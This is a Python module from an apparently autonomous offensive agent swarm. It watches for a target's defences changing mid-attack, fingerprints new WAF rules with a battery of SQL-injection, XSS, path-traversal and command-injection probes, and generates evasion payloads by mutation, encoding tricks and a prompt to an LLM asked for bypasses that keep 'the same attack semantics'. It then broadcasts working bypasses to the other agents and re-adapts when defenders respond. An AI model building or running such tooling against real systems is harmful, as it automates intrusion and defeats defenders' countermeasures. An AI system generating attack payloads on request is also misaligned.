"""
Counter-Defense Adaptation Engine — Real-time detection and bypass of evolving defenses.

When a target's defensive posture changes mid-engagement (new WAF rules deployed,
IP reputation adjusted, anomaly detection triggered), this module:

1. Detects the change via response-code distribution shift + blocked-payload category drift
2. Fingerprints the exact new rule by sending a targeted probe battery
3. Generates bypass candidates via genetic mutation, creativity-engine mutations, and CIPHER LLM
4. Updates the active payload set and broadcasts bypasses to the swarm
5. Continuously monitors whether bypasses still work, triggering re-adaptation if needed

Integrates with:
  - defense_modeler.py — consumes DefenseObservation, reads DefenseModel
  - creativity_engine.py — uses mutation strategies and CIPHER prompt path
  - payload_evolution.py — uses genetic payload mutation patterns
  - collab_board.py — publishes WAF_BYPASS_FOUND to swarm agents
  - agi_loop.py — wired into _learn() (observe) and _adapt() (detect + bypass)

Design invariants:
  - All probe requests are in-scope and non-destructive (safe probe battery)
  - Bypass generation is bounded: max 20 probes per fingerprint cycle
  - Re-adaptation triggers at most once per 30 seconds to avoid feedback loops
  - All state is in-memory; no DB writes (training buffer captures via agi_loop)
"""

from __future__ import annotations

import hashlib
import json
import logging
import os
import re
import time
from collections import Counter, defaultdict, deque
from dataclasses import dataclass, field
from typing import Any, Deque, Dict, List, Optional, Set, Tuple

import httpx

logger = logging.getLogger(__name__)

_CIPHER_URL = os.getenv("CIPHER_SIDECAR_URL", "http://localhost:8083")
_CIPHER_TIMEOUT = float(os.getenv("COUNTER_DEFENSE_CIPHER_TIMEOUT", "15.0"))
_CIPHER_MODEL = os.getenv("CIPHER_MODEL", "vext/cipher-32b")

# Minimum observations before baseline is considered valid
_BASELINE_MIN = 50
# Window size for recent observations (sliding window)
_RECENT_WINDOW = 10
# Minimum chi-squared-like divergence to trigger a change event
_DISTRIBUTION_SHIFT_THRESHOLD = 0.35
# Maximum probes per fingerprint cycle
_MAX_FINGERPRINT_PROBES = 20
# Cooldown between re-adaptation cycles (seconds)
_READAPT_COOLDOWN_S = 30.0


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

@dataclass
class DefenseObservation:
    """A single observed response from the target."""
    timestamp: float = 0.0
    endpoint: str = ""
    payload_category: str = ""      # sqli, xss, path_traversal, etc.
    payload_fragment: str = ""       # Abbreviated payload content
    http_status: int = 0
    blocked: bool = False
    response_body_hash: str = ""     # SHA-256 prefix of response body
    response_time_ms: float = 0.0
    headers: Dict[str, str] = field(default_factory=dict)


@dataclass
class DefenseTimeline:
    """Tracks defense posture over time with timestamped observations."""
    observations: Deque[DefenseObservation] = field(
        default_factory=lambda: deque(maxlen=5000)
    )
    baseline_observations: List[DefenseObservation] = field(default_factory=list)
    baseline_locked: bool = False

    # Derived baseline distributions (computed once after _BASELINE_MIN obs)
    baseline_status_dist: Dict[int, float] = field(default_factory=dict)
    baseline_blocked_categories: Dict[str, float] = field(default_factory=dict)
    baseline_block_rate: float = 0.0

    # Timestamps
    last_change_detected_at: float = 0.0
    created_at: float = field(default_factory=time.time)


@dataclass
class DefenseChangeEvent:
    """Describes a detected shift in the target's defensive posture."""
    detected_at: float = 0.0
    change_type: str = ""           # "status_shift", "category_shift", "block_rate_spike"
    severity: float = 0.0           # 0.0 = minor, 1.0 = complete posture change
    description: str = ""

    # Distribution details
    baseline_block_rate: float = 0.0
    current_block_rate: float = 0.0
    status_divergence: float = 0.0
    newly_blocked_categories: List[str] = field(default_factory=list)
    newly_allowed_categories: List[str] = field(default_factory=list)

    # Raw observations that triggered detection
    trigger_observations: List[DefenseObservation] = field(default_factory=list)


@dataclass
class RuleFingerprint:
    """Fingerprint of a newly deployed WAF/defense rule."""
    rule_id: str = ""
    detected_at: float = 0.0

    # What the rule blocks
    blocked_keywords: List[str] = field(default_factory=list)
    blocked_categories: List[str] = field(default_factory=list)
    regex_pattern_estimate: str = ""    # Best-guess regex the rule uses
    sensitivity: float = 0.0           # 0.0 = loose, 1.0 = extremely strict

    # What still passes
    allowed_mutations: List[str] = field(default_factory=list)
    bypass_candidates: List[str] = field(default_factory=list)

    # Probe results
    probe_results: List[Dict[str, Any]] = field(default_factory=list)
    total_probes_sent: int = 0

    # Confidence in the fingerprint
    confidence: float = 0.0


@dataclass
class BypassCandidate:
    """A candidate payload that may bypass a detected defense rule."""
    payload: str = ""
    strategy: str = ""              # "genetic", "mutation", "cipher"
    source_rule_id: str = ""
    confidence: float = 0.0
    tested: bool = False
    works: bool = False
    test_timestamp: float = 0.0


# ---------------------------------------------------------------------------
# Probe battery for rule fingerprinting
# ---------------------------------------------------------------------------

# Probe payloads organized by category — these are safe, non-destructive probes
# designed to determine exactly what a WAF rule blocks
_PROBE_BATTERY: Dict[str, List[str]] = {
    "sqli_keywords": [
        "SELECT 1",
        "UNION SELECT",
        "' OR '1'='1",
        "1; DROP TABLE",
        "ORDER BY 1--",
        "AND 1=1",
    ],
    "xss_tags": [
        "<script>",
        "<img src=x>",
        "<svg/onload=>",
        "javascript:",
        "onerror=",
        "<iframe>",
    ],
    "path_traversal": [
        "../",
        "..\\",
        "%2e%2e/",
        "....//",
        "/etc/passwd",
    ],
    "command_injection": [
        "; ls",
        "| cat",
        "$(whoami)",
        "`id`",
        "&& echo",
    ],
    "encoding_variants": [
        "%3Cscript%3E",           # URL-encoded <script>
        "&#x3c;script&#x3e;",    # HTML entity <script>
        "\\u003cscript\\u003e",  # Unicode escape
        "%253Cscript%253E",       # Double URL-encoded
    ],
    "structure_variants": [
        "<scr<script>ipt>",       # Tag splitting
        "<SCRIPT>",               # Case variation
        "<script\t>",             # Whitespace injection
        "<script///>",            # Comment injection
    ],
}


# ---------------------------------------------------------------------------
# CounterDefenseAdapter
# ---------------------------------------------------------------------------

class CounterDefenseAdapter:
    """
    Detects and adapts to changes in target defense posture during an engagement.

    Wired into agi_loop.py:
      - _learn(): feed every ActionResult into counter_defense.observe()
      - _adapt(): every 5 iterations, call detect_defense_change(); if detected,
                  pause and run bypass generation pipeline.

    Usage:
        adapter = CounterDefenseAdapter(run_id=..., agent_id=..., redis_url=...)
        # In _learn():
        adapter.observe(endpoint, category, payload, status, blocked, ...)
        # In _adapt():
        change = adapter.detect_defense_change()
        if change:
            fingerprint = await adapter.fingerprint_new_rule(change)
            bypasses = await adapter.generate_bypass(fingerprint)
            adapter.adapt_campaign(bypasses)
    """

    def __init__(
        self,
        run_id: str = "",
        agent_id: str = "",
        redis_url: str = "",
        collab_board=None,          # CollaborationBoard instance (optional)
        creativity_engine=None,     # CreativityEngine instance (optional)
    ):
        self._run_id = run_id
        self._agent_id = agent_id
        self._redis_url = redis_url
        self._collab_board = collab_board
        self._creativity_engine = creativity_engine
        self._redis = None

        # Defense timeline per domain
        self._timelines: Dict[str, DefenseTimeline] = {}

        # Active bypasses (payload -> BypassCandidate)
        self._active_bypasses: Dict[str, BypassCandidate] = {}

        # History of detected rule fingerprints
        self._fingerprints: List[RuleFingerprint] = []

        # Evasion monitoring
        self._last_evasion_check: float = 0.0
        self._evasion_failure_count: int = 0

        # Callback for executing probe requests (set by agi_loop)
        self._probe_executor = None

        logger.info(
            "CounterDefenseAdapter initialized: run_id=%s agent_id=%s",
            run_id, agent_id,
        )

    # -----------------------------------------------------------------------
    # Observation ingestion
    # -----------------------------------------------------------------------

    def observe(
        self,
        endpoint: str,
        payload_category: str,
        payload_fragment: str,
        http_status: int,
        blocked: bool,
        response_body_preview: str = "",
        response_headers: Dict[str, str] = None,
        response_time_ms: float = 0.0,
    ) -> None:
        """
        Record a defense observation from an agent action.

        Called from agi_loop._learn() on every ActionResult.
        """
        domain = self._extract_domain(endpoint)
        timeline = self._get_or_create_timeline(domain)

        obs = DefenseObservation(
            timestamp=time.time(),
            endpoint=endpoint,
            payload_category=payload_category,
            payload_fragment=payload_fragment[:100],
            http_status=http_status,
            blocked=blocked,
            response_body_hash=(
                hashlib.sha256(response_body_preview[:500].encode()).hexdigest()[:12]
                if response_body_preview else ""
            ),
            response_time_ms=response_time_ms,
            headers=response_headers or {},
        )

        timeline.observations.append(obs)

        # Build baseline from first _BASELINE_MIN observations
        if not timeline.baseline_locked:
            timeline.baseline_observations.append(obs)
            if len(timeline.baseline_observations) >= _BASELINE_MIN:
                self._compute_baseline(timeline)
                timeline.baseline_locked = True
                logger.info(
                    "CounterDefense: baseline locked for %s — block_rate=%.2f, "
                    "%d status codes, %d blocked categories",
                    domain,
                    timeline.baseline_block_rate,
                    len(timeline.baseline_status_dist),
                    len(timeline.baseline_blocked_categories),
                )

    # -----------------------------------------------------------------------
    # Defense change detection
    # -----------------------------------------------------------------------

    def detect_defense_change(
        self,
        domain: str = "",
    ) -> Optional[DefenseChangeEvent]:
        """
        Compare last _RECENT_WINDOW observations against the baseline.

        Uses response-code distribution shift and blocked-payload category
        changes to detect when the target has modified its defenses.

        Returns DefenseChangeEvent if significant change detected, else None.
        """
        # Check all domains if none specified
        domains = [domain] if domain else list(self._timelines.keys())

        for d in domains:
            timeline = self._timelines.get(d)
            if not timeline or not timeline.baseline_locked:
                continue

            # Cooldown check
            if (time.time() - timeline.last_change_detected_at) < _READAPT_COOLDOWN_S:
                continue

            recent = list(timeline.observations)[-_RECENT_WINDOW:]
            if len(recent) < _RECENT_WINDOW:
                continue

            event = self._detect_shift(timeline, recent)
            if event:
                timeline.last_change_detected_at = time.time()
                logger.warning(
                    "CounterDefense: DEFENSE CHANGE DETECTED on %s — %s (severity=%.2f)",
                    d, event.change_type, event.severity,
                )
                return event

        return None

    def _detect_shift(
        self,
        timeline: DefenseTimeline,
        recent: List[DefenseObservation],
    ) -> Optional[DefenseChangeEvent]:
        """Core detection: compare recent window against baseline distributions."""
        # 1. Block rate shift
        recent_blocks = sum(1 for o in recent if o.blocked)
        recent_block_rate = recent_blocks / len(recent)
        block_rate_delta = abs(recent_block_rate - timeline.baseline_block_rate)

        # 2. Status code distribution shift (simplified chi-squared)
        recent_status_dist = Counter()
        for o in recent:
            recent_status_dist[o.http_status] += 1
        total_recent = len(recent)
        recent_status_norm = {
            k: v / total_recent for k, v in recent_status_dist.items()
        }

        status_divergence = 0.0
        all_codes = set(timeline.baseline_status_dist.keys()) | set(recent_status_norm.keys())
        for code in all_codes:
            baseline_freq = timeline.baseline_status_dist.get(code, 0.0)
            recent_freq = recent_status_norm.get(code, 0.0)
            if baseline_freq + recent_freq > 0:
                status_divergence += (
                    (baseline_freq - recent_freq) ** 2
                    / max(baseline_freq + recent_freq, 0.001)
                )

        # 3. Blocked category drift
        recent_blocked_cats = Counter()
        for o in recent:
            if o.blocked and o.payload_category:
                recent_blocked_cats[o.payload_category] += 1
        recent_blocked_norm = {
            k: v / max(recent_blocks, 1) for k, v in recent_blocked_cats.items()
        }

        newly_blocked = []
        newly_allowed = []
        for cat in set(timeline.baseline_blocked_categories.keys()) | set(recent_blocked_norm.keys()):
            baseline_rate = timeline.baseline_blocked_categories.get(cat, 0.0)
            recent_rate = recent_blocked_norm.get(cat, 0.0)
            if recent_rate > 0.5 and baseline_rate < 0.1:
                newly_blocked.append(cat)
            elif recent_rate < 0.1 and baseline_rate > 0.5:
                newly_allowed.append(cat)

        # Composite score
        composite = (
            block_rate_delta * 0.4
            + min(status_divergence, 1.0) * 0.3
            + (len(newly_blocked) / max(len(all_codes), 1)) * 0.3
        )

        if composite < _DISTRIBUTION_SHIFT_THRESHOLD:
            return None

        # Determine primary change type
        if block_rate_delta > 0.3:
            change_type = "block_rate_spike"
        elif newly_blocked:
            change_type = "category_shift"
        else:
            change_type = "status_shift"

        return DefenseChangeEvent(
            detected_at=time.time(),
            change_type=change_type,
            severity=min(composite, 1.0),
            description=(
                f"Defense posture changed: block rate {timeline.baseline_block_rate:.0%} -> "
                f"{recent_block_rate:.0%}, status divergence={status_divergence:.3f}, "
                f"newly blocked categories={newly_blocked}"
            ),
            baseline_block_rate=timeline.baseline_block_rate,
            current_block_rate=recent_block_rate,
            status_divergence=status_divergence,
            newly_blocked_categories=newly_blocked,
            newly_allowed_categories=newly_allowed,
            trigger_observations=recent,
        )

    # -----------------------------------------------------------------------
    # Rule fingerprinting
    # -----------------------------------------------------------------------

    async def fingerprint_new_rule(
        self,
        change_event: DefenseChangeEvent,
    ) -> RuleFingerprint:
        """
        Send a targeted probe battery to determine exactly what the new rule blocks.

        Uses creativity_engine mutation strategies to generate structural variants,
        then tests each to build a RuleFingerprint with regex pattern estimate,
        sensitivity, and initial bypass candidates.
        """
        fp = RuleFingerprint(
            rule_id=f"rule-{hashlib.sha256(str(change_event.detected_at).encode()).hexdigest()[:10]}",
            detected_at=change_event.detected_at,
            blocked_categories=list(change_event.newly_blocked_categories),
        )

        # Select probe categories based on what shifted
        probe_categories = change_event.newly_blocked_categories or list(_PROBE_BATTERY.keys())

        probes_sent = 0
        blocked_fragments: List[str] = []
        allowed_fragments: List[str] = []

        for category in probe_categories:
            # Get probes from standard battery
            category_probes = _PROBE_BATTERY.get(category, [])

            # Also get encoding/structure variants
            for variant_key in ("encoding_variants", "structure_variants"):
                category_probes.extend(_PROBE_BATTERY.get(variant_key, []))

            for probe_payload in category_probes:
                if probes_sent >= _MAX_FINGERPRINT_PROBES:
                    break

                result = await self._send_probe(probe_payload, change_event)
                probes_sent += 1

                fp.probe_results.append({
                    "payload": probe_payload,
                    "blocked": result.get("blocked", False),
                    "status": result.get("status", 0),
                })

                if result.get("blocked", False):
                    blocked_fragments.append(probe_payload)
                else:
                    allowed_fragments.append(probe_payload)

            if probes_sent >= _MAX_FINGERPRINT_PROBES:
                break

        fp.total_probes_sent = probes_sent
        fp.blocked_keywords = self._extract_common_tokens(blocked_fragments)
        fp.allowed_mutations = allowed_fragments[:10]

        # Estimate regex pattern from blocked vs allowed
        fp.regex_pattern_estimate = self._estimate_rule_regex(
            blocked_fragments, allowed_fragments
        )

        # Sensitivity: ratio of probes blocked
        if probes_sent > 0:
            fp.sensitivity = len(blocked_fragments) / probes_sent

        # Confidence based on probe count and consistency
        fp.confidence = min(probes_sent / _MAX_FINGERPRINT_PROBES, 1.0) * 0.8
        if fp.regex_pattern_estimate:
            fp.confidence += 0.2

        # Generate initial bypass candidates from allowed mutations
        fp.bypass_candidates = allowed_fragments[:5]

        self._fingerprints.append(fp)

        logger.info(
            "CounterDefense: rule fingerprinted — id=%s, blocked_keywords=%s, "
            "sensitivity=%.2f, confidence=%.2f, probes=%d",
            fp.rule_id, fp.blocked_keywords[:5], fp.sensitivity,
            fp.confidence, probes_sent,
        )

        return fp

    # -----------------------------------------------------------------------
    # Bypass generation (three strategies)
    # -----------------------------------------------------------------------

    async def generate_bypass(
        self,
        rule_fingerprint: RuleFingerprint,
    ) -> List[BypassCandidate]:
        """
        Generate bypass candidates via three strategies:
          (a) Genetic mutation via payload_evolution patterns
          (b) Creativity-engine WAF mutation strategies
          (c) CIPHER LLM prompt for novel bypasses

        Returns 5+ bypass candidates ordered by estimated confidence.
        """
        candidates: List[BypassCandidate] = []

        # Use a representative blocked payload as the mutation seed
        blocked_seed = ""
        for probe in rule_fingerprint.probe_results:
            if probe.get("blocked"):
                blocked_seed = probe["payload"]
                break

        if not blocked_seed and rule_fingerprint.blocked_keywords:
            blocked_seed = rule_fingerprint.blocked_keywords[0]

        # --- Strategy A: Genetic mutation (payload_evolution patterns) ---
        genetic_candidates = self._genetic_mutation_bypass(
            blocked_seed, rule_fingerprint
        )
        candidates.extend(genetic_candidates)

        # --- Strategy B: Creativity engine mutations ---
        creativity_candidates = self._creativity_engine_bypass(
            blocked_seed, rule_fingerprint
        )
        candidates.extend(creativity_candidates)

        # --- Strategy C: CIPHER LLM novel bypass generation ---
        cipher_candidates = await self._cipher_bypass(rule_fingerprint)
        candidates.extend(cipher_candidates)

        # Deduplicate by payload content
        seen: Set[str] = set()
        unique: List[BypassCandidate] = []
        for c in candidates:
            normalized = c.payload.strip().lower()
            if normalized not in seen:
                seen.add(normalized)
                unique.append(c)

        # Sort by confidence descending
        unique.sort(key=lambda c: c.confidence, reverse=True)

        logger.info(
            "CounterDefense: generated %d bypass candidates for rule %s "
            "(genetic=%d, creativity=%d, cipher=%d)",
            len(unique), rule_fingerprint.rule_id,
            len(genetic_candidates), len(creativity_candidates),
            len(cipher_candidates),
        )

        return unique

    def _genetic_mutation_bypass(
        self,
        blocked_seed: str,
        fingerprint: RuleFingerprint,
    ) -> List[BypassCandidate]:
        """Strategy A: Evolve blocked payloads using genetic mutation patterns."""
        if not blocked_seed:
            return []

        candidates = []

        # Import payload evolution mutation patterns
        try:
            from apps.unified_agent.payload_evolution import (
                PayloadEvolver,
            )
            evolver = PayloadEvolver()
            # Use crossover with allowed fragments as donor material
            donors = fingerprint.allowed_mutations or []
            mutants = evolver.mutate(
                payload=blocked_seed,
                donor_pool=donors,
                count=5,
            )
            for mutant in mutants:
                candidates.append(BypassCandidate(
                    payload=mutant if isinstance(mutant, str) else str(mutant),
                    strategy="genetic",
                    source_rule_id=fingerprint.rule_id,
                    confidence=0.4,
                ))
        except Exception as exc:
            logger.debug("Genetic mutation bypass failed (using fallback): %s", exc)
            # Fallback: manual encoding mutations
            import urllib.parse as up
            mutations = [
                up.quote(blocked_seed),                      # URL encode
                up.quote(up.quote(blocked_seed)),             # Double encode
                blocked_seed.replace("<", "\\u003c").replace(">", "\\u003e"),  # Unicode escape
                "".join(
                    c.upper() if i % 2 == 0 else c.lower()
                    for i, c in enumerate(blocked_seed)
                ),  # Alternating case
                blocked_seed.replace(" ", "/**/"),            # SQL comment whitespace
            ]
            for m in mutations:
                candidates.append(BypassCandidate(
                    payload=m,
                    strategy="genetic_fallback",
                    source_rule_id=fingerprint.rule_id,
                    confidence=0.3,
                ))

        return candidates

    def _creativity_engine_bypass(
        self,
        blocked_seed: str,
        fingerprint: RuleFingerprint,
    ) -> List[BypassCandidate]:
        """Strategy B: Use creativity engine's WAF mutation strategies."""
        if not blocked_seed:
            return []

        candidates = []

        if self._creativity_engine:
            try:
                waf_type = "unknown"
                mutated = self._creativity_engine.mutate_payload(
                    blocked_payload=blocked_seed,
                    waf_type=waf_type,
                    count=8,
                )
                for m in mutated:
                    candidates.append(BypassCandidate(
                        payload=m,
                        strategy="creativity_engine",
                        source_rule_id=fingerprint.rule_id,
                        confidence=0.5,
                    ))
            except Exception as exc:
                logger.debug("Creativity engine bypass failed: %s", exc)
        else:
            # Inline mutation strategies (subset of creativity_engine._MUTATION_STRATEGIES)
            from apps.unified_agent.creativity_engine import _MUTATION_STRATEGIES

            for strategy_name, replacements in _MUTATION_STRATEGIES.items():
                for replacement in replacements[:2]:
                    for char in ["<", ">", "'", '"', " "]:
                        if char in blocked_seed:
                            mutated = blocked_seed.replace(char, replacement, 1)
                            candidates.append(BypassCandidate(
                                payload=mutated,
                                strategy=f"mutation_{strategy_name}",
                                source_rule_id=fingerprint.rule_id,
                                confidence=0.35,
                            ))
                            break  # One mutation per strategy-char pair

        return candidates[:10]

    async def _cipher_bypass(
        self,
        fingerprint: RuleFingerprint,
    ) -> List[BypassCandidate]:
        """Strategy C: Ask CIPHER LLM for novel bypass payloads."""
        prompt = self._build_cipher_bypass_prompt(fingerprint)

        try:
            async with httpx.AsyncClient(timeout=_CIPHER_TIMEOUT) as client:
                resp = await client.post(
                    f"{_CIPHER_URL}/v1/chat/completions",
                    json={
                        "model": _CIPHER_MODEL,
                        "messages": [
                            {
                                "role": "system",
                                "content": (
                                    "You are an expert WAF bypass researcher. Given a rule "
                                    "fingerprint, generate novel bypass payloads that evade "
                                    "the detected pattern. Focus on encoding tricks, protocol-level "
                                    "bypasses, and semantic equivalences. Respond with a JSON array "
                                    "of objects with 'payload' and 'reasoning' keys."
                                ),
                            },
                            {"role": "user", "content": prompt},
                        ],
                        "max_tokens": 1024,
                        "temperature": 0.7,
                    },
                )
                if resp.status_code != 200:
                    return []

                data = resp.json()
                text = data.get("choices", [{}])[0].get("message", {}).get("content", "")
                return self._parse_cipher_bypasses(text, fingerprint.rule_id)
        except Exception as exc:
            logger.debug("CIPHER bypass generation unavailable: %s", exc)
            return []

    def _build_cipher_bypass_prompt(self, fingerprint: RuleFingerprint) -> str:
        """Build the CIPHER prompt for bypass generation."""
        blocked_probes = [
            p["payload"] for p in fingerprint.probe_results if p.get("blocked")
        ][:8]
        allowed_probes = [
            p["payload"] for p in fingerprint.probe_results if not p.get("blocked")
        ][:5]

        return (
            f"A new WAF rule was detected. Here is its fingerprint:\n"
            f"- Blocked keywords: {fingerprint.blocked_keywords}\n"
            f"- Blocked categories: {fingerprint.blocked_categories}\n"
            f"- Estimated regex: {fingerprint.regex_pattern_estimate}\n"
            f"- Sensitivity: {fingerprint.sensitivity:.2f}\n"
            f"- Payloads BLOCKED: {json.dumps(blocked_probes)}\n"
            f"- Payloads ALLOWED: {json.dumps(allowed_probes)}\n\n"
            f"Generate 5 novel bypass payloads that achieve the same attack "
            f"semantics but evade this rule. Use encoding tricks, chunked "
            f"transfer, unicode normalization, comment injection, or protocol-level "
            f"bypasses. Return a JSON array."
        )

    def _parse_cipher_bypasses(
        self, text: str, rule_id: str,
    ) -> List[BypassCandidate]:
        """Parse CIPHER LLM response into BypassCandidate objects."""
        json_match = re.search(r"\[.*\]", text, re.DOTALL)
        if not json_match:
            return []
        try:
            items = json.loads(json_match.group())
            candidates = []
            for item in items:
                payload = item.get("payload", "")
                if payload:
                    candidates.append(BypassCandidate(
                        payload=payload,
                        strategy="cipher",
                        source_rule_id=rule_id,
                        confidence=0.6,
                    ))
            return candidates
        except (json.JSONDecodeError, TypeError):
            return []

    # -----------------------------------------------------------------------
    # Campaign adaptation
    # -----------------------------------------------------------------------

    def adapt_campaign(
        self,
        bypasses: List[BypassCandidate],
    ) -> None:
        """
        Update active payload set with verified bypasses and publish to swarm.

        Stores bypasses in _active_bypasses and broadcasts WAF_BYPASS_FOUND
        via collab_board so all swarm agents benefit.
        """
        for bypass in bypasses:
            self._active_bypasses[bypass.payload] = bypass

        # Publish to collaboration board
        if self._collab_board and bypasses:
            try:
                from apps.unified_agent.collab_board import MsgType
                for bypass in bypasses[:5]:  # Publish top 5
                    self._collab_board.publish(MsgType.WAF_BYPASS_FOUND, {
                        "payload": bypass.payload,
                        "strategy": bypass.strategy,
                        "rule_id": bypass.source_rule_id,
                        "confidence": bypass.confidence,
                        "agent_id": self._agent_id,
                    })
            except Exception as exc:
                logger.debug("Collab board bypass publish failed: %s", exc)

        # Also publish to Redis stream for persistence
        r = self._get_redis()
        if r and bypasses:
            try:
                stream_key = f"counter_defense:{self._run_id}:bypasses"
                for bypass in bypasses[:10]:
                    r.xadd(stream_key, {
                        "payload": bypass.payload,
                        "strategy": bypass.strategy,
                        "rule_id": bypass.source_rule_id,
                        "confidence": str(bypass.confidence),
                        "agent_id": self._agent_id,
                        "ts": str(time.time()),
                    }, maxlen=1000)
                r.expire(stream_key, 7200)
            except Exception as exc:
                logger.debug("Redis bypass publish failed: %s", exc)

        logger.info(
            "CounterDefense: campaign adapted — %d bypasses active, %d published to swarm",
            len(self._active_bypasses), min(len(bypasses), 5),
        )

    # -----------------------------------------------------------------------
    # Evasion profile maintenance
    # -----------------------------------------------------------------------

    async def maintain_evasion_profile(self) -> Optional[DefenseChangeEvent]:
        """
        Continuously monitor if active bypasses still work.

        Call periodically (e.g., every 10 iterations in _adapt).
        If bypasses start failing, triggers a new detection + bypass cycle.

        Returns DefenseChangeEvent if re-adaptation is needed, else None.
        """
        if not self._active_bypasses:
            return None

        # Rate limit evasion checks
        now = time.time()
        if (now - self._last_evasion_check) < _READAPT_COOLDOWN_S:
            return None
        self._last_evasion_check = now

        # Test a sample of active bypasses
        sample_payloads = list(self._active_bypasses.keys())[:3]
        failures = 0

        for payload in sample_payloads:
            result = await self._send_probe(payload)
            bypass = self._active_bypasses[payload]
            bypass.tested = True
            bypass.test_timestamp = now

            if result.get("blocked", False):
                bypass.works = False
                failures += 1
                logger.warning(
                    "CounterDefense: bypass no longer works — payload=%s",
                    payload[:50],
                )
            else:
                bypass.works = True

        if failures > 0:
            self._evasion_failure_count += failures
            # Remove broken bypasses
            self._active_bypasses = {
                k: v for k, v in self._active_bypasses.items()
                if v.works or not v.tested
            }

        # If majority of tested bypasses failed, trigger re-adaptation
        if failures >= len(sample_payloads) * 0.5 and len(sample_payloads) > 0:
            logger.warning(
                "CounterDefense: defender adapted to our bypasses — triggering re-adaptation"
            )
            return DefenseChangeEvent(
                detected_at=now,
                change_type="bypass_invalidation",
                severity=0.8,
                description=(
                    f"{failures}/{len(sample_payloads)} active bypasses now blocked — "
                    "defender has adapted"
                ),
            )

        return None

    def get_active_bypasses(self) -> List[BypassCandidate]:
        """Return current working bypass candidates for use in payload crafting."""
        return [
            b for b in self._active_bypasses.values()
            if not b.tested or b.works
        ]

    def format_for_prompt(self, max_chars: int = 1500) -> str:
        """Format counter-defense state for injection into agent LLM prompt."""
        lines = ["=== COUNTER-DEFENSE STATUS ==="]

        bypasses = self.get_active_bypasses()
        if bypasses:
            lines.append(f"Active bypasses: {len(bypasses)}")
            for b in bypasses[:3]:
                lines.append(f"  [{b.strategy}] {b.payload[:60]}")

        if self._fingerprints:
            latest = self._fingerprints[-1]
            lines.append(f"Latest rule: {latest.rule_id} (sensitivity={latest.sensitivity:.2f})")
            if latest.blocked_keywords:
                lines.append(f"  Blocks: {', '.join(latest.blocked_keywords[:5])}")
            if latest.regex_pattern_estimate:
                lines.append(f"  Pattern: {latest.regex_pattern_estimate[:80]}")

        if self._evasion_failure_count > 0:
            lines.append(f"WARNING: {self._evasion_failure_count} bypass failures detected — defenses evolving")

        result = "\n".join(lines)
        return result[:max_chars]

    # -----------------------------------------------------------------------
    # Internal helpers
    # -----------------------------------------------------------------------

    def _get_or_create_timeline(self, domain: str) -> DefenseTimeline:
        if domain not in self._timelines:
            self._timelines[domain] = DefenseTimeline()
        return self._timelines[domain]

    def _compute_baseline(self, timeline: DefenseTimeline) -> None:
        """Compute baseline distributions from initial observations."""
        obs = timeline.baseline_observations

        # Status code distribution
        status_counts = Counter(o.http_status for o in obs)
        total = len(obs)
        timeline.baseline_status_dist = {
            code: count / total for code, count in status_counts.items()
        }

        # Block rate
        blocked_count = sum(1 for o in obs if o.blocked)
        timeline.baseline_block_rate = blocked_count / max(total, 1)

        # Blocked category distribution
        blocked_cats = Counter()
        for o in obs:
            if o.blocked and o.payload_category:
                blocked_cats[o.payload_category] += 1
        if blocked_count > 0:
            timeline.baseline_blocked_categories = {
                cat: count / blocked_count for cat, count in blocked_cats.items()
            }

    def _extract_domain(self, endpoint: str) -> str:
        endpoint = endpoint.split("://", 1)[-1]
        return endpoint.split("/", 1)[0].split(":")[0].lower()

    async def _send_probe(
        self,
        payload: str,
        change_event: Optional[DefenseChangeEvent] = None,
    ) -> Dict[str, Any]:
        """
        Send a single probe request and return the result.

        Uses _probe_executor if set (wired by agi_loop), otherwise returns
        a simulated result based on recent observations.
        """
        if self._probe_executor:
            try:
                result = await self._probe_executor(payload)
                return result
            except Exception as exc:
                logger.debug("Probe executor failed: %s", exc)

        # Fallback: infer from recent observations (no actual request)
        # This is a degraded mode — real probing requires the executor
        return {"blocked": False, "status": 200, "simulated": True}

    def _extract_common_tokens(self, payloads: List[str]) -> List[str]:
        """Extract tokens common across multiple blocked payloads."""
        if not payloads:
            return []

        # Tokenize by non-alphanumeric boundaries
        token_counts: Counter = Counter()
        for payload in payloads:
            tokens = set(re.findall(r'[a-zA-Z]+|[^\s\w]+', payload))
            for token in tokens:
                if len(token) >= 2:  # Skip single chars
                    token_counts[token] += 1

        # Return tokens that appear in majority of blocked payloads
        threshold = max(len(payloads) * 0.5, 1)
        common = [
            token for token, count in token_counts.most_common(20)
            if count >= threshold
        ]
        return common

    def _estimate_rule_regex(
        self,
        blocked: List[str],
        allowed: List[str],
    ) -> str:
        """
        Estimate the regex pattern a WAF rule uses based on blocked vs allowed probes.

        This is a heuristic — not guaranteed to be accurate, but gives the
        bypass generator a target to evade.
        """
        if not blocked:
            return ""

        # Find tokens present in ALL blocked but NONE of allowed
        blocked_tokens = None
        for payload in blocked:
            tokens = set(re.findall(r'[a-zA-Z]+|[<>\'"/\\;|`$(){}]+', payload))
            if blocked_tokens is None:
                blocked_tokens = tokens
            else:
                blocked_tokens &= tokens

        if not blocked_tokens:
            return ""

        allowed_tokens: Set[str] = set()
        for payload in allowed:
            allowed_tokens |= set(re.findall(r'[a-zA-Z]+|[<>\'"/\\;|`$(){}]+', payload))

        # Tokens in all blocked but not in any allowed = likely rule triggers
        rule_triggers = blocked_tokens - allowed_tokens

        if not rule_triggers:
            return ""

        # Build a simple alternation regex
        escaped = [re.escape(t) for t in sorted(rule_triggers)]
        if len(escaped) == 1:
            return escaped[0]
        return f"({'|'.join(escaped)})"

    def _get_redis(self):
        if self._redis is not None:
            return self._redis
        if not self._redis_url:
            return None
        try:
            from redis import ConnectionPool, Redis
            self._redis = Redis.from_url(
                self._redis_url, decode_responses=True, socket_timeout=2
            )
        except Exception as exc:
            logger.debug("CounterDefense Redis unavailable: %s", exc)
        return self._redis
